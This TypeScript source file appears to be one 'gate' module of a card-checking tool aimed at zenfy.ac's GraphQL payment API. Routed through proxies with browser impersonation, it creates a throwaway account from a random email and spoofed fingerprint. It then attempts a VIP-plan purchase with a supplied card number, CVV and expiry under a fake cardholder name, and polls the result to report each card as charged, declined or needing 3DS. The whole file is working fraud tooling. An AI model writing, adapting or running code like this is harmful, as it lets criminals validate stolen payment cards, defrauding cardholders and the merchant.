import { randomUUID } from "node:crypto";
import { Impit } from "impit";
import type { GateModule, GateResult } from "@/models/gate";
import { classifyVipStatus, responses } from "@/gates/solidgate/responses";

const apiUrl = "https://api.zenfy.ac/graphql";
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";
const timeoutMs = 60_000;

const clientInfo = JSON.stringify({
  id: "web.zenfy",
  dtype: "phone",
  ccode: "USD",
  lang: "en",
  locale: "en",
  os: "Android",
  osv: null,
  did: "EFFBBF4C-96EC-42D7-87B3-F37B77D2F210",
  dname: null,
  decsep: ".",
  csymbol: ".",
  screen: "1536x864",
  timezone: "Asia/Calcutta",
  push: 0,
  buildv: "4.1.0",
});

const emailDomains = ["indigobook.com", "gmail.com", "outlook.com"];
const cardHolders = ["Rahul Sarkar", "Test User", "Michael Carter", "Sarah Bennett", "Daniel Reed"];

function pick<T>(list: readonly T[]): T {
  return list[Math.floor(Math.random() * list.length)] as T;
}

function randomEmail(): string {
  const domain = pick(emailDomains);
  let digits = "";
  for (let index = 0; index < 9; index += 1) {
    digits += String(Math.floor(Math.random() * 10));
  }
  return `user${digits}@${domain}`;
}

function expMonth(month: number): number {
  return Number(String(month).padStart(2, "0"));
}

function expYear(year: number): number {
  const value = String(year);
  return Number(value.length === 2 ? `20${value}` : value);
}

type Http = (
  url: string,
  init?: RequestInit,
) => Promise<{ status: number; text: () => Promise<string>; headers: Headers }>;

function createHttp(proxyUrl: string | undefined): Http {
  const client = new Impit({
    browser: "chrome",
    proxyUrl,
    timeout: timeoutMs,
    ignoreTlsErrors: true,
  });
  return async (url, init = {}) => {
    const headers: Record<string, string> = {};
    if (init.headers) {
      for (const [key, value] of new Headers(init.headers).entries()) {
        headers[key] = value;
      }
    }
    const response = await client.fetch(url, {
      method: (init.method ?? "GET") as "GET" | "POST",
      headers,
      body: init.body as string | undefined,
    });
    return {
      status: response.status,
      headers: response.headers,
      text: () => response.text(),
    };
  };
}

type Json = Record<string, unknown>;

function parseJson(text: string): Json {
  try {
    const parsed = JSON.parse(text) as unknown;
    if (parsed && typeof parsed === "object" && !Array.isArray(parsed)) {
      return parsed as Json;
    }
  } catch {
    void 0;
  }
  return {};
}

function asRecord(value: unknown): Json {
  return value && typeof value === "object" && !Array.isArray(value) ? (value as Json) : {};
}

function formErrors(errors: unknown): string[] {
  if (!Array.isArray(errors)) return [];
  return errors
    .map((entry) => asRecord(entry).message)
    .filter((message): message is string => typeof message === "string" && message.length > 0);
}

function errorKey(errors: unknown): string {
  if (!Array.isArray(errors)) return "";
  return errors.map((entry) => String(asRecord(entry).message ?? "")).join(" ").toLowerCase();
}

export const gate: GateModule = {
  command: "zfy",
  category: "charge",
  async check({ card, parsedProxy }) {
    const http = createHttp(parsedProxy?.url);
    const state = { xsrf: "", cookies: new Map<string, string>() };

    const gql = async (body: Record<string, unknown>): Promise<Json> => {
      const headers: Record<string, string> = {
        accept: "*/*",
        "accept-language": "en-US,en;q=0.9",
        "cache-control": "no-cache",
        client: clientInfo,
        "content-type": "application/json",
        origin: "https://zenfy.ac",
        pragma: "no-cache",
        referer: "https://zenfy.ac/pay-wall",
        "user-agent": userAgent,
      };
      if (state.xsrf) headers["x-xsrf-token"] = state.xsrf;
      const cookie = [...state.cookies.entries()].map(([k, v]) => `${k}=${v}`).join("; ");
      if (cookie) headers.cookie = cookie;
      const response = await http(apiUrl, {
        method: "POST",
        headers,
        body: JSON.stringify(body),
      });
      for (const value of response.headers.getSetCookie()) {
        const pair = value.split(";")[0]?.trim() ?? "";
        const eq = pair.indexOf("=");
        if (eq > 0) state.cookies.set(pair.slice(0, eq), pair.slice(eq + 1));
      }
      return parseJson(await response.text());
    };

    try {
      const uuid = randomUUID();
      const email = randomEmail();
      const registration = await gql({
        variables: {
          input: {
            fingerprintId: uuid.replace(/-/g, ""),
            email,
            age: "26-35",
            gender: "female",
            utmLabels: JSON.stringify({
              utm_funnel: "remote-job-trial-v4",
              utm_source: "google",
              utm_medium: "cpm",
              utm_campaignID: "24641315701",
              uuid,
              uuid_ts: String(Date.now()),
              initial_utm_source: "google",
              initialClickDt: String(Date.now()),
            }),
            uuid,
            clientMutationId: randomUUID(),
          },
          countryCode: "IN",
          uuid,
        },
        query:
          "\n  mutation UserRegistration($input: UserRegistrationMutationInput!, $countryCode: String, $uuid: String) {\n    userRegistration(input: $input) {\n      viewer {\n        xsrfToken\n        flow {\n          funnel\n          paywall\n        }\n      }\n      errors {\n        key\n        message\n      }\n    }\n  }\n",
      });
      const reg = asRecord(asRecord(registration.data).userRegistration);
      const viewer = asRecord(reg.viewer);
      state.xsrf = typeof viewer.xsrfToken === "string" ? viewer.xsrfToken : "";
      const regErrors = formErrors(reg.errors);
      if (regErrors.length > 0 || !state.xsrf) {
        return responses.error(regErrors.length > 0 ? regErrors[0] : "Registration failed");
      }

      const buy = await gql({
        variables: {
          input: {
            clientMutationId: randomUUID(),
            productId: "7days_vip_plan_v0_pw_zf",
            gateway: "solidgate",
            currencyCode: "USD",
            creditCardInput: {
              number: card.number,
              cvc: card.cvv,
              expMonth: expMonth(card.month),
              expYear: expYear(card.year),
              cardholderName: pick(cardHolders),
              identityDocument: null,
            },
            async: true,
            idempotencyKey: randomUUID(),
          },
        },
        query:
          "mutation BuyVip($input: BuyVipMutationInput!) {\n  buyVip(input: $input) {\n    eventId\n    amountReceived\n    declineMessage\n    declineDescription\n    paymentProcessing\n    paymentId\n    approvalUrl\n    orderId\n    needThreeDSecure\n    verify3dsUrl\n    errors {\n      key\n      message\n    }\n  }\n}",
      });
      const buyData = asRecord(asRecord(buy.data).buyVip);
      const errors = formErrors(buyData.errors);
      if (errors.length > 0) {
        const key = errorKey(buyData.errors);
        if (key.includes("payment_processor")) {
          return responses.declined("Processor Rejected");
        }
        return responses.declined(errors[0] as string);
      }
      const orderId = typeof buyData.orderId === "string" ? buyData.orderId : "";
      if (!orderId) {
        const decline = typeof buyData.declineMessage === "string" ? buyData.declineMessage : "";
        return decline ? responses.declined(decline) : responses.error("Order id missing");
      }

      const deadline = Date.now() + 25_000;
      let lastStatus = "";
      while (Date.now() < deadline) {
        const statusResponse = await gql({
          operationName: "PaymentStatusQuery",
          variables: { orderId },
          query:
            "query PaymentStatusQuery($orderId: String!) {\n  viewer {\n    paymentStatus(orderId: $orderId) {\n      status\n      eventId\n      amountReceived\n      paymentId\n      verify3dsUrl\n      declineMessage\n      declineDescription\n    }\n  }\n}",
        });
        const ps = asRecord(asRecord(asRecord(statusResponse.data).viewer).paymentStatus);
        lastStatus = typeof ps.status === "string" ? ps.status : "";
        const result: GateResult = classifyVipStatus({
          status: lastStatus,
          declineMessage: typeof ps.declineMessage === "string" ? ps.declineMessage : "",
          declineDescription: typeof ps.declineDescription === "string" ? ps.declineDescription : "",
          verify3dsUrl: typeof ps.verify3dsUrl === "string" ? ps.verify3dsUrl : "",
          amountReceived: ps.amountReceived,
        });
        if (result.status === "charged" || result.status === "declined") {
          return result;
        }
        if (lastStatus === "NEED_3DS") {
          return result;
        }
        await new Promise((resolve) => setTimeout(resolve, 1500));
      }

      if (lastStatus === "PROCESSING") {
        return responses.declined("Processing");
      }
      return responses.error("Payment status unclear");
    } catch (error) {
      const message = error instanceof Error ? error.message : "Gate request failed";
      return responses.error(message);
    }
  },
};